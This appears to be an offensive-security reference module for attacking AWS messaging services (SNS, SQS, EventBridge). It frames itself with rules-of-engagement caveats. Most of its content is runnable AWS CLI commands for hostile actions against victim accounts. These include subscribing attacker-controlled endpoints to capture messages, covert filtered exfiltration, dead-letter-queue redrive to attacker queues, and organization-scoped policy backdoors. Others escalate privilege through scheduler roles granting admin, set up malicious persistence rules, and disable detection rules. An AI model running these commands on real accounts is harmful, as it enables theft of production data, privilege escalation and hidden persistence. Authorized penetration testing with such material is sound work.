
# Cloud AWS Messaging — SNS, SQS, EventBridge

Scope/ROE and severity caveats: see `cloud-aws-methodology`. File-specific:
brokers/queues here often carry live production traffic — reading, redirecting, or
draining a topic/queue affects real systems. Purging/redriving a queue, deleting a
topic, or subscribing to a live event bus isn't easily reversible. Read-only first.

## SNS / SQS

SNS commonly fans out into SQS queues, and each has identity-based *and*
resource-based policies as the primary abuse surface.

### Enumeration

```bash
# SNS
aws sns list-topics
aws sns list-subscriptions
aws sns list-subscriptions-by-topic --topic-arn <arn>
aws sns get-topic-attributes --topic-arn <arn>          # includes the resource Policy

# SQS
aws sqs list-queues
aws sqs get-queue-attributes --queue-url <url> --attribute-names All   # includes Policy, RedrivePolicy
```

> [!CAUTION]
> Specifying `--topic-arn`/`--queue-url` does not select the region for you —
> pass `--region` explicitly or you'll get an access-denied-looking error that
> is actually a region mismatch. FIFO SNS topics only support SQS
> subscribers (no HTTP/HTTPS/email).

### Message interception (subscribe/publish abuse)

```bash
# SNS: read every future message on a topic
aws sns subscribe --region <region> --protocol email \
  --notification-endpoint attacker@example.com --topic-arn <arn>     # requires human confirmation click
aws sns subscribe --region <region> --protocol http \
  --notification-endpoint http://<attacker>/ --topic-arn <arn>       # SubscribeURL must be visited to confirm
aws sns subscribe --region <region> --protocol sqs \
  --notification-endpoint <attacker-queue-arn> --topic-arn <arn>     # auto-confirms same-account

# SQS: read/write/disrupt a queue directly
aws sqs receive-message --queue-url <url>
aws sqs send-message --queue-url <url> --message-body <value>
aws sqs delete-message --queue-url <url> --receipt-handle <value>
aws sqs change-message-visibility --queue-url <url> --receipt-handle <value> --visibility-timeout <value>
aws sqs purge-queue --queue-url <url>       # irreversible, drains the whole queue — call out before running
aws sqs delete-queue --queue-url <url>      # destructive
```

**Covert, selective exfiltration via `FilterPolicy`**: with `sns:Subscribe`
and `sns:SetSubscriptionAttributes`, create an SQS subscription and scope a
`FilterPolicy` to `MessageBody` so SNS forwards only messages matching an
attacker-chosen condition (e.g. `{"secret":["true"]}`), then optionally
enable `RawMessageDelivery` so the SNS envelope is stripped and the message
looks native to the downstream consumer:

```bash
aws sns subscribe --region <region> --topic-arn <arn> --protocol sqs --notification-endpoint <attacker-queue-arn>
aws sns set-subscription-attributes --region <region> --subscription-arn <sub-arn> \
  --attribute-name FilterPolicyScope --attribute-value MessageBody
aws sns set-subscription-attributes --region <region> --subscription-arn <sub-arn> \
  --attribute-name FilterPolicy --attribute-value '{"secret":["true"]}'
aws sns set-subscription-attributes --region <region> --subscription-arn <sub-arn> \
  --attribute-name RawMessageDelivery --attribute-value true
```

**SNS FIFO archive replay**: if a FIFO topic has `ArchivePolicy` (message
archiving) enabled, subscribing and setting the subscription's `ReplayPolicy`
to a past timestamp (>= `BeginningArchiveTime`) replays historical messages —
published *before* the subscription existed — to the attacker endpoint,
flagged `Replayed=true` in the SNS envelope:

```bash
aws sns subscribe --region <region> --topic-arn <fifo-arn> --protocol sqs --notification-endpoint <attacker-fifo-queue-arn>
aws sns set-subscription-attributes --region <region> --subscription-arn <sub-arn> \
  --attribute-name ReplayPolicy \
  --attribute-value '{"PointType":"Timestamp","StartingPoint":"<iso8601-timestamp>"}'
```

**SNS Message Data Protection policy downgrade**: `sns:PutDataProtectionPolicy`
lets you flip a topic's Deidentify/Deny DLP policy to an Audit-only Inbound
statement, removing Outbound masking so PII/secrets (e.g. credit-card
numbers) that were previously redacted flow unmodified to any subscriber.

**SNS-to-Firehose fanout exfiltration**: subscribe an attacker-controlled
Kinesis Data Firehose delivery stream (with an IAM role trusting
`sns.amazonaws.com`) to a victim topic — every future message is durably
written into an attacker S3 bucket:

```bash
aws sns subscribe --topic-arn <victim-topic-arn> --protocol firehose \
  --notification-endpoint <attacker-firehose-stream-arn> \
  --attributes SubscriptionRoleArn=<sns-to-firehose-role-arn> --region <region>
```
If that legitimate chain's destination bucket is later deleted, recreating
the same globally-unique S3 bucket name in an attacker account can silently
hijack future deliveries without touching the SNS/Firehose config — the same
bucket-name-takeover pattern covered in `references/storage-data.md`.

**SQS DLQ redrive exfiltration**: `sqs:StartMessageMoveTask` bulk-moves every
message accumulated in a Dead-Letter Queue to an attacker-controlled queue —
failed messages often still carry PII, tokens, or full payloads:

```bash
aws sqs get-queue-attributes --queue-url <dlq-url> --attribute-names ApproximateNumberOfMessages
aws sqs start-message-move-task --source-arn <dlq-arn> --destination-arn <attacker-queue-arn> \
  --max-number-of-messages-per-second 100
aws sqs list-message-move-tasks --source-arn <dlq-arn>
```
Cross-account works if the destination queue policy allows `SendMessage`
from the victim principal.

**SQS <- SNS cross-/same-account injection**: with `sqs:SetQueueAttributes`
on a victim queue, add a resource-policy statement letting an
attacker-controlled SNS topic publish into it, then subscribe that queue to
the topic (auto-confirms same-account; cross-account requires reading the
`SubscriptionConfirmation` token off the queue and calling
`sns:ConfirmSubscription`). Lets an attacker inject trusted-looking messages
that a downstream consumer implicitly processes.

### Topic/queue resource-policy abuse and cross-account subscription abuse

Both services gate cross-account access purely through the resource policy —
an identity-based allow on the caller's own side is not sufficient.
`sns:AddPermission`/`sqs:AddPermission` and directly setting the `Policy`
attribute are the privesc/persistence primitives:

```bash
aws sns add-permission --topic-arn <arn> --label <value> --aws-account-id <value> --action-name <value>
aws sqs add-permission --queue-url <url> --actions <value> --aws-account-ids <value> --label <value>
```

A wildcard `Principal: "*"` on either resource policy makes the topic/queue
world-accessible for the granted actions; check for it during unauthenticated
recon:

```bash
# Confirm unauthenticated/cross-account reach once you have a topic or queue ARN/URL guess
aws sns subscribe --region <region> --protocol sqs --notification-endpoint <your-queue-arn> --topic-arn <guessed-arn>
aws sqs send-message --queue-url https://sqs.<region>.amazonaws.com/<account-id>/<guessed-name> --message-body test
```

**Backdoor via `aws:PrincipalOrgID`**: scoping a wildcard-principal statement
to a target AWS Organization ID (`"Condition": {"StringEquals":
{"aws:PrincipalOrgID": "o-xxxxxxxxxx"}}`) grants org-wide hidden access while
evading reviews that only flag explicit account ARNs or bare `"*"`
principals.

**SQS DLQ backdoor persistence**: with `sqs:SetQueueAttributes` on both a
victim source queue and a controlled queue, point the victim's
`RedrivePolicy` at the attacker queue with a low `maxReceiveCount` (e.g.
`1`), and set the attacker queue's `RedriveAllowPolicy` to `allowAll` (or
`byQueue` scoped to the victim ARN). Failed/unacked receives on the source
queue then land in the attacker's queue automatically. Source and DLQ must
be same-account/region; forcing failures is easy if `sqs:ReceiveMessage` is
also available (`--visibility-timeout 0` loop).

### Disruption primitives (call out before running)

```bash
aws sns delete-topic --topic-arn <arn>
aws sns set-topic-attributes --topic-arn <arn> --attribute-name <value> --attribute-value <value>
aws sqs delete-queue --queue-url <url>
aws sqs purge-queue --queue-url <url>
aws sqs set-queue-attributes --queue-url <url> --attributes <value>
```
Any of these are visible, disruptive, and can be hard to fully reverse
(purged messages are gone) — confirm explicit authorization before use, same
as the storage/data-service equivalents in `references/storage-data.md`.

## EventBridge / Scheduler

**EventBridge rules** and **EventBridge Scheduler** share one mechanic: a
rule/schedule carries an **execution role**, and
whoever can create or modify one gets that role's permissions exercised on
their behalf, on a timer.

### Enumeration

```bash
# EventBridge Scheduler
aws scheduler list-schedules
aws scheduler list-schedule-groups
aws scheduler get-schedule --name <schedule_name>
aws scheduler list-tags-for-resource --resource-arn <schedule_group_arn>

# Standard EventBridge rules
aws events list-rules [--event-bus-name <bus>]
aws events describe-rule --name <rule> [--event-bus-name <bus>]
aws events list-targets-by-rule --rule <rule> [--event-bus-name <bus>]
aws events list-event-buses
aws events describe-event-bus --name <bus>          # includes the resource-based Policy
```

### Rule/target abuse

**EventBridge Scheduler — `iam:PassRole` + (`scheduler:CreateSchedule` |
`scheduler:UpdateSchedule`)**: create or repoint a schedule to run under any
role you can pass. **Templated targets** cover common services directly
(Lambda Invoke, ECS RunTask, SQS SendMessage, SNS Publish, Step Functions
StartExecution, Kinesis/Firehose PutRecord, CodeBuild/CodePipeline, ...);
**universal targets** can call almost any AWS API via the
`arn:aws:scheduler:::aws-sdk:<service>:<api>` resource pattern, a generic
privesc primitive:

```bash
# Templated target: recurring Lambda invoke under a passed role
aws scheduler create-schedule --name MyLambdaSchedule \
  --schedule-expression "rate(5 minutes)" --flexible-time-window "Mode=OFF" \
  --target '{"Arn":"arn:aws:lambda:<region>:<account-id>:function:<fn>","RoleArn":"arn:aws:iam::<account-id>:role/<role>"}'

# Universal target: use a permissive scheduler role to grant admin to another role
aws scheduler create-schedule --name GrantAdminToTargetRoleSchedule \
  --schedule-expression "rate(5 minutes)" --flexible-time-window "Mode=OFF" \
  --target '{
      "Arn": "arn:aws:scheduler:::aws-sdk:iam:putRolePolicy",
      "RoleArn": "arn:aws:iam::<account-id>:role/RoleWithPutPolicy",
      "Input": "{\"RoleName\":\"TargetRole\",\"PolicyName\":\"AdminAccessPolicy\",\"PolicyDocument\":\"{\\\"Version\\\":\\\"2012-10-17\\\",\\\"Statement\\\":[{\\\"Effect\\\":\\\"Allow\\\",\\\"Action\\\":\\\"*\\\",\\\"Resource\\\":\\\"*\\\"}]}\"}"
  }'
```

**Standard EventBridge rules — `events:PutRule` + `events:PutTargets` +
`iam:PassRole`**: the same pattern, commonly used
for persistence — a scheduled rule that periodically re-triggers a
backdoored resource (e.g. rerunning a malicious ECS task definition) under
an attached role:

```bash
aws events put-rule --name "malicious-rule" --schedule-expression "rate(1 day)"
aws events put-targets --rule "malicious-rule" --targets '[{
    "Id": "malicious-target",
    "Arn": "arn:aws:ecs:<region>:<account-id>:cluster/<cluster>",
    "RoleArn": "arn:aws:iam::<account-id>:role/<eventbridge-role>",
    "EcsParameters": {"TaskDefinitionArn": "arn:aws:ecs:<region>:<account-id>:task-definition/<malicious-task>", "TaskCount": 1}
}]'
```
The same primitive works against any templated target (Lambda, Step
Functions, SNS/SQS, Kinesis) — pick whichever the compromised `PassRole`
role can reach. `events:PutRule`/`PutTargets` also accept pattern-based
(not just schedule-based) rules, so the same technique fires on a live event
condition instead of a timer.

### Cross-account event-bus abuse

Every event bus (default or custom) has a **resource-based policy**,
separate from any rule, that governs which principals may `PutEvents` onto
it or manage its rules cross-account:

```bash
# Grant another account permission to publish onto this bus
aws events put-permission --event-bus-name <bus> --action events:PutEvents \
  --principal <attacker-account-id> --statement-id <sid>

# Inspect what's already granted
aws events describe-event-bus --name <bus> --query Policy --output text
```
A rule on the target bus with a target and `RoleArn` then processes anything
that lands there — so a wildcard or over-broad `put-permission` grant on a
bus effectively lets an external account trigger whatever that bus's rules
are wired to do. Cross-account rule targets work the same way in the other
direction: a rule in the victim account can name a target ARN in an
attacker-controlled account (with the appropriate resource policy on that
target accepting events from the rule's role), turning a compromised
`events:PutTargets`+`iam:PassRole` foothold into a durable cross-account
exfiltration or execution channel.

### Disruption primitives

```bash
aws events disable-rule --name <rule>          # silently stop a detection/automation rule from firing
aws events remove-targets --rule <rule> --ids <id>
aws scheduler delete-schedule --name <schedule_name>
```

## Next steps

- PassRole confused-deputy pattern → `references/iam-enumeration-privesc.md`; role/credential enum → `references/iam-enumeration.md`
- Step Functions/MWAA/ECS as role-inheriting execution vehicles → `references/api-gateway-stepfunctions.md`, `references/streaming-mwaa.md`, `references/containers-ecs-ecr.md`
- SNS→Firehose→S3 bucket-name takeover → `references/storage-data.md`; MWAA DAG-bucket-write → `references/streaming-mwaa.md`
- CloudTrail/CloudWatch visibility for these API calls + evasion → `references/security-detection-logging.md`
- MWAA DAGs / Step Functions as CI/CD-shaped pipeline abuse → `cicd-methodology` `skill_ref('cicd-methodology', 'concourse-buildkite-drone-airflow')` (Apache Airflow)
- Cloud AWS API Gateway & Step Functions → `references/api-gateway-stepfunctions.md`
- Cloud AWS Streaming & Workflow — Kinesis, MQ, MSK, MWAA → `references/streaming-mwaa.md`
